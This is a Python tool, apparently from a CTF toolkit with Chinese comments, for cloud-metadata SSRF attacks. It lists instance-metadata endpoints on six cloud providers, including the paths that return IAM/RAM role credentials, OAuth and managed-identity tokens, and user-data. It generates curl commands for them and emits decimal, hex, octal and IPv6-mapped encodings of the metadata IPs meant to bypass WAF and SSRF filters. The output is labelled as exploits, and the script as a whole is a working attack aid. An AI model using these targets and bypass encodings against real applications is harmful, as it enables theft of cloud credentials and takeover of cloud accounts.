#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""cloud_ssrf_meta.py — 云元数据（IMDS）SSRF 目标表 & 绕过编码识别：AWS / GCP / Azure / 阿里云 / 腾讯云 / DigitalOcean（CTFkit · Cloud 原创 · 第 23 轮）

两种模式（互斥）：
  --provider aws|gcp|azure|aliyun|tencent|digitalocean|all
      输出该云的元数据端点表：url、method、必需 headers、说明、curl 一行命令；aws 另附 IMDSv2（先 PUT /latest/api/token 拿 token，再带 X-aws-ec2-metadata-token）。
  --url http://…（可配合 --path 可选）
      识别 URL 指向哪朵云：把 host 解析成规范 IPv4——支持十进制整数（2852039166）、0x 十六进制、前导零八进制、点分混合（0251.0376.0251.0374）、
      ::ffff:169.254.169.254 映射；命中 169.254.169.254（aws/azure/digitalocean/gcp 也用它）、100.100.100.200（aliyun）、metadata.google.internal / metadata.tencentyun.com 等；
      同时给出该 IP 的常见 WAF/SSRF 绕过写法（十进制/十六进制/八进制/IPv6 映射）。
常见元数据地址：AWS 169.254.169.254 /latest/meta-data/（IAM 凭证 /latest/meta-data/iam/security-credentials/<role>）；
GCP metadata.google.internal /computeMetadata/v1/（header Metadata-Flavor: Google）；
Azure 169.254.169.254 /metadata/instance?api-version=2021-02-01（header Metadata: true）；
阿里云 100.100.100.200 /latest/meta-data/；腾讯云 metadata.tencentyun.com /latest/meta-data/；DO 169.254.169.254 /metadata/v1/。

用法示例：
    python scripts/cloud/cloud_ssrf_meta.py --provider aws --json
    python scripts/cloud/cloud_ssrf_meta.py --url http://2852039166/latest/meta-data/ --json
"""
import argparse
import json
import sys
from urllib.parse import urlparse

PROVIDERS = {
    "aws": {"name": "AWS EC2", "ip": "169.254.169.254", "hosts": ["169.254.169.254"],
            "targets": [
                {"url": "http://169.254.169.254/latest/meta-data/", "method": "GET", "headers": {}, "note": "元数据根目录（IMDSv1）"},
                {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "method": "GET", "headers": {}, "note": "列出 IAM Role 名 → 再请求 /<role> 拿 AccessKeyId/SecretAccessKey/Token"},
                {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>", "method": "GET", "headers": {}, "note": "临时凭证（高价值）"},
                {"url": "http://169.254.169.254/latest/meta-data/instance-id", "method": "GET", "headers": {}, "note": "实例 ID"},
                {"url": "http://169.254.169.254/latest/meta-data/hostname", "method": "GET", "headers": {}, "note": "内网主机名"},
                {"url": "http://169.254.169.254/latest/user-data", "method": "GET", "headers": {}, "note": "启动脚本（常含初始化密码/密钥）"},
                {"url": "http://169.254.169.254/latest/api/token", "method": "PUT", "headers": {"X-aws-ec2-metadata-token-ttl-seconds": "21600"}, "note": "IMDSv2 第一步：拿 token（SSRF 需能发 PUT + 改 header）"},
                {"url": "http://169.254.169.254/latest/meta-data/", "method": "GET", "headers": {"X-aws-ec2-metadata-token": "<token>"}, "note": "IMDSv2 第二步：带 token 请求"}]},
    "gcp": {"name": "GCP", "ip": "169.254.169.254", "hosts": ["metadata.google.internal", "metadata.goog", "169.254.169.254"],
            "targets": [
                {"url": "http://metadata.google.internal/computeMetadata/v1/", "method": "GET", "headers": {"Metadata-Flavor": "Google"}, "note": "根目录（必须带 Metadata-Flavor: Google，否则 403）"},
                {"url": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", "method": "GET", "headers": {"Metadata-Flavor": "Google"}, "note": "默认服务账号 OAuth token"},
                {"url": "http://metadata.google.internal/computeMetadata/v1/project/project-id", "method": "GET", "headers": {"Metadata-Flavor": "Google"}, "note": "项目 ID"},
                {"url": "http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true", "method": "GET", "headers": {"Metadata-Flavor": "Google"}, "note": "实例自定义属性（常放启动脚本/密钥）"}]},
    "azure": {"name": "Azure", "ip": "169.254.169.254", "hosts": ["169.254.169.254"],
              "targets": [
                  {"url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01", "method": "GET", "headers": {"Metadata": "true"}, "note": "实例信息（必须带 Metadata: true）"},
                  {"url": "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", "method": "GET", "headers": {"Metadata": "true"}, "note": "托管身份 token"},
                  {"url": "http://169.254.169.254/metadata/instance/compute/userData?api-version=2021-01-01&format=text", "method": "GET", "headers": {"Metadata": "true"}, "note": "userData（启动脚本/base64）"}]},
    "aliyun": {"name": "阿里云 ECS", "ip": "100.100.100.200", "hosts": ["100.100.100.200"],
               "targets": [
                   {"url": "http://100.100.100.200/latest/meta-data/", "method": "GET", "headers": {}, "note": "元数据根目录"},
                   {"url": "http://100.100.100.200/latest/meta-data/ram/security-credentials/", "method": "GET", "headers": {}, "note": "RAM 角色列表 → /<role> 拿临时凭证"},
                   {"url": "http://100.100.100.200/latest/meta-data/instance-id", "method": "GET", "headers": {}, "note": "实例 ID"},
                   {"url": "http://100.100.100.200/latest/user-data", "method": "GET", "headers": {}, "note": "启动脚本"}]},
    "tencent": {"name": "腾讯云 CVM", "ip": "169.254.0.23", "hosts": ["metadata.tencentyun.com", "169.254.0.23"],
                "targets": [
                    {"url": "http://metadata.tencentyun.com/latest/meta-data/", "method": "GET", "headers": {}, "note": "元数据根目录"},
                    {"url": "http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/", "method": "GET", "headers": {}, "note": "CAM 角色列表 → /<role> 拿凭证"},
                    {"url": "http://metadata.tencentyun.com/latest/meta-data/instance-id", "method": "GET", "headers": {}, "note": "实例 ID"},
                    {"url": "http://metadata.tencentyun.com/latest/user-data", "method": "GET", "headers": {}, "note": "启动脚本"}]},
    "digitalocean": {"name": "DigitalOcean", "ip": "169.254.169.254", "hosts": ["169.254.169.254"],
                     "targets": [
                         {"url": "http://169.254.169.254/metadata/v1/", "method": "GET", "headers": {}, "note": "根目录"},
                         {"url": "http://169.254.169.254/metadata/v1.json", "method": "GET", "headers": {}, "note": "整份元数据 JSON（含 SSH 公钥等）"},
                         {"url": "http://169.254.169.254/metadata/v1/user-data", "method": "GET", "headers": {}, "note": "启动脚本"}]},
}
IP_OWNERS = {"169.254.169.254": ["aws", "azure", "digitalocean", "gcp"], "100.100.100.200": ["aliyun"],
             "169.254.0.23": ["tencent"], "metadata.google.internal": ["gcp"], "metadata.goog": ["gcp"], "metadata.tencentyun.com": ["tencent"]}


def norm_host(host: str):
    """把各种 IP 写法归一成点分 IPv4；域名原样返回。"""
    h = host.strip().lower().strip("[]")
    if h.startswith("::ffff:"):
        h = h[7:]
    if h in ("metadata.google.internal", "metadata.goog", "metadata.tencentyun.com"):
        return h
    parts = h.split(".")
    if len(parts) == 1:
        try:
            if h.startswith("0x"):
                n = int(h, 16)
            elif h.startswith("0") and h != "0":
                n = int(h, 8)
            elif h.isdigit():
                n = int(h, 10)
            else:
                return h
            if 0 <= n <= 0xFFFFFFFF:
                return ".".join(str((n >> s) & 0xFF) for s in (24, 16, 8, 0))
        except ValueError:
            return h
    if len(parts) == 4:
        nums = []
        for p in parts:
            try:
                if p.startswith("0x"):
                    nums.append(int(p, 16))
                elif len(p) > 1 and p.startswith("0"):
                    nums.append(int(p, 8))
                else:
                    nums.append(int(p, 10))
            except ValueError:
                return h
        if all(0 <= x <= 255 for x in nums):
            return ".".join(str(x) for x in nums)
    return h


def ip_variants(ip: str):
    try:
        a, b, c, d = (int(x) for x in ip.split("."))
    except ValueError:
        return [ip]
    n = (a << 24) | (b << 16) | (c << 8) | d
    return [ip, str(n), "0x%08x" % n, "0%o" % n, "0x%02x.0x%02x.0x%02x.0x%02x" % (a, b, c, d),
            "0%o.0%o.0%o.0%o" % (a, b, c, d), "::ffff:" + ip]


def curl_of(t):
    parts = ["curl -s"]
    if t["method"] != "GET":
        parts.append("-X " + t["method"])
    for k, v in t["headers"].items():
        parts.append("-H '%s: %s'" % (k, v))
    parts.append("'" + t["url"] + "'")
    return " ".join(parts)


def main():
    ap = argparse.ArgumentParser(description="云元数据 SSRF 目标表 & 绕过编码识别：--provider 列端点 / --url 识别归属云",
                                 epilog="示例: cloud_ssrf_meta.py --provider aws --json 或 --url http://2852039166/latest/meta-data/")
    ap.add_argument("--provider", default="", choices=["aws", "gcp", "azure", "aliyun", "tencent", "digitalocean", "all"])
    ap.add_argument("--url", default="", help="待识别的 SSRF URL")
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()

    def fail(msg, code=2):
        print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
        return code

    if a.provider:
        keys = [a.provider] if a.provider != "all" else list(PROVIDERS)
        targets = []
        for k in keys:
            p = PROVIDERS[k]
            for t in p["targets"]:
                targets.append({"provider": k, "provider_name": p["name"], "url": t["url"], "method": t["method"],
                                "headers": t["headers"], "note": t["note"], "curl": curl_of(t)})
        log = ["[云元数据 SSRF 目标] provider=%s，共 %d 条端点" % (a.provider, len(targets))]
        for t in targets:
            log.append("  (%s) %s %s  %s%s" % (t["provider"], t["method"], t["url"], t["note"], ("  headers=" + json.dumps(t["headers"])) if t["headers"] else ""))
        out = {"ok": True, "mode": "targets", "provider": a.provider, "count": len(targets), "targets": targets}
        print(json.dumps(out, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
        return 0
    if a.url:
        u = urlparse(a.url.strip())
        if not u.netloc:
            return fail("URL 需要含 host，例如 http://169.254.169.254/latest/meta-data/")
        host_raw = u.hostname or ""
        canon = norm_host(host_raw)
        owners = IP_OWNERS.get(canon, [])
        if not owners and canon == "169.254.169.254":
            owners = ["aws", "azure", "digitalocean", "gcp"]
        variants = ip_variants(canon) if canon.count(".") == 3 else [canon]
        exploits = []
        if owners:
            for k in owners:
                for t in PROVIDERS[k]["targets"][:3]:
                    exploits.append({"provider": k, "curl": curl_of(t), "url": t["url"], "headers": t["headers"]})
        log = ["[SSRF URL 识别] %s → host=%s 规范化=%s" % (a.url, host_raw, canon)]
        log.append("  匹配云: %s" % (", ".join("%s(%s)" % (k, PROVIDERS[k]["name"]) for k in owners) or "未命中已知元数据地址"))
        log.append("  绕过写法: %s" % ", ".join(variants))
        for e in exploits[:6]:
            log.append("  → [%s] %s" % (e["provider"], e["curl"]))
        out = {"ok": True, "mode": "detect", "input_url": a.url, "host_raw": host_raw, "host_canonical": canon,
               "matched_providers": owners, "variants": variants, "exploits": exploits}
        print(json.dumps(out, ensure_ascii=False, indent=1) if a.json else "\n".join(log))
        return 0
    return fail("需要 --provider 或 --url")


if __name__ == "__main__":
    sys.exit(main())